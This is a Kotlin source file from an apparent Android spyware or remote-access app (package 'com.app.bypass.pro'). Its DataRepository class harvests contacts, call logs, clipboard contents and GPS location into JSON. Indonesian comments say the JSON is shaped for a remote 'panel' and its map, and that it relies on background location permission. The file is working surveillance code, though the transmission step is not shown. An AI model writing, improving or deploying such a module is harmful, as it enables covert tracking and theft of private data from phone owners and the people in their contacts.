package com.app.bypass.pro

import android.util.Log
import kotlinx.coroutines.suspendCancellableCoroutine
import org.json.JSONArray
import org.json.JSONObject
import kotlin.coroutines.resume

class DataRepository(
    private val callLogsRetriever: CallLogsRetriever,
    private val contactsRetriever: ContactsRetriever,
    private val clipboardRetriever: GetClipboard,
    private val locationRetriever: LocationUtils
) {

    private fun createErrorResponse(message: String): String {
        return JSONObject().apply {
            put("error", message)
        }.toString()
    }

    private fun createEmptyArrayResponse(key: String): String {
        return JSONObject().apply {
            put(key, JSONArray())
        }.toString()
    }



    /**
     * Get Contacts
     */
    fun getContactsData(): String {
        return try {
            val contacts = contactsRetriever.getAllContacts()
            if (contacts.isNotEmpty()) {
                val contactsArray = JSONArray()
                contacts.forEach { contact ->
                    contactsArray.put(
                        JSONObject().apply {
                            put("name", contact.name)
                            put("phoneNumber", contact.phoneNumber)
                        }
                    )
                }
                JSONObject().apply { put("contacts", contactsArray) }.toString()
            } else {
                createEmptyArrayResponse("contacts")
            }
        } catch (e: SecurityException) {
            Log.e("DataRepository", "Contacts permission denied", e)
            createErrorResponse("Contacts permission denied.")
        }
    }

    /**
     * Get Call Logs Data
     */
    fun getCallLogsData(): String {
        return try {
            val callLogs = callLogsRetriever.getCallLogs()
            if (callLogs.isNotEmpty()) {
                val callLogsArray = JSONArray()
                callLogs.forEach { log ->
                    callLogsArray.put(
                        JSONObject().apply {
                            put("phoneNumber", log.phoneNumber)
                            put("date", log.date)
                            put("duration", log.duration)
                            put("type", log.type)
                        }
                    )
                }
                JSONObject().apply { put("callLogs", callLogsArray) }.toString()
            } else {
                createEmptyArrayResponse("callLogs")
            }
        } catch (e: SecurityException) {
            Log.e("dataRepository", "Call logs permission denied", e)
            createErrorResponse("Call logs permission denied.")
        }
    }

    /**
     * Get Clipboard
     */
    fun getClipboardData(): String  {
        return try {
            val clipboard = clipboardRetriever.getClipboardData()
            JSONObject().apply {
                put("clipboard", clipboard.ifEmpty { "" })
            }.toString()
        } catch (e: Exception) {
            Log.e("DataRepository", "Error accessing clipboard data", e)
            createErrorResponse("Unable to retrieve clipboard data.")
        }
    }

    /**
     * Get Location — FIX: selalu balas cepat (<15s), format konsisten lastKnownLocation
     * + sertakan accuracy/provider/time agar panel & map bisa parse semua jalur.
     * Sebelumnya: retry 4x2.5s lastKnown (yang memang null) lalu requestLocationUpdates
     * tanpa timeout + wrapper updatedLocation yang tidak dikenali panel -> map kosong.
     */
    fun fetchLocation(onLocationUpdate: (String) -> Unit) {
        // Guard agar callback hanya sekali (hindari double RESP)
        var done = false
        fun once(json: String) {
            if (!done) { done = true; onLocationUpdate(json) }
        }
        fun locJson(lat: Double, lng: Double, acc: Float?, provider: String?, time: Long): String {
            return JSONObject().apply {
                put("lastKnownLocation", JSONObject().apply {
                    put("latitude", lat)
                    put("longitude", lng)
                    // FIX: sertakan juga alias lat/lng agar parser panel yang berbeda tetap cocok
                    put("lat", lat)
                    put("lng", lng)
                    if (acc != null) { put("accuracy", acc); put("acc", acc) }
                    put("provider", provider ?: "fused")
                    put("time", time)
                })
            }.toString()
        }

        val handler = android.os.Handler(android.os.Looper.getMainLooper())
        var retries = 0
        val maxRetries = 2 // FIX: 2x1.5s = 3s untuk lastKnown, lalu langsung HIGH_ACCURACY (total <15s)

        // Timeout global 15 detik — panel tidak boleh hang
        handler.postDelayed({
            once(createErrorResponse("Unable to fetch location (timeout). Pastikan GPS aktif & izin lokasi background diberikan."))
        }, 15000)

        fun attempt() {
            locationRetriever.getLastKnownLocation { location ->
                if (done) return@getLastKnownLocation
                if (location != null) {
                    once(locJson(location.latitude, location.longitude,
                        if (location.hasAccuracy()) location.accuracy else null,
                        location.provider, location.time))
                } else if (retries < maxRetries) {
                    retries++
                    handler.postDelayed({ if (!done) attempt() }, 1500)
                } else {
                    // Fallback HIGH_ACCURACY satu kali (ada timeout internal 12s)
                    try {
                        locationRetriever.requestLocationUpdates { updatedLocation ->
                            if (done) return@requestLocationUpdates
                            if (updatedLocation != null) {
                                once(locJson(updatedLocation.latitude, updatedLocation.longitude,
                                    if (updatedLocation.hasAccuracy()) updatedLocation.accuracy else null,
                                    updatedLocation.provider, updatedLocation.time))
                            } else {
                                once(createErrorResponse("Unable to fetch updated location. GPS mati / izin lokasi ditolak."))
                            }
                        }
                    } catch (e: Exception) {
                        once(createErrorResponse("Location error: ${e.message}"))
                    }
                }
            }
        }
        attempt()
    }

    suspend fun getLocationData(): String {
        return suspendCancellableCoroutine { continuation ->
            fetchLocation { locationString ->
                continuation.resume(locationString)
            }
        }
    }
}
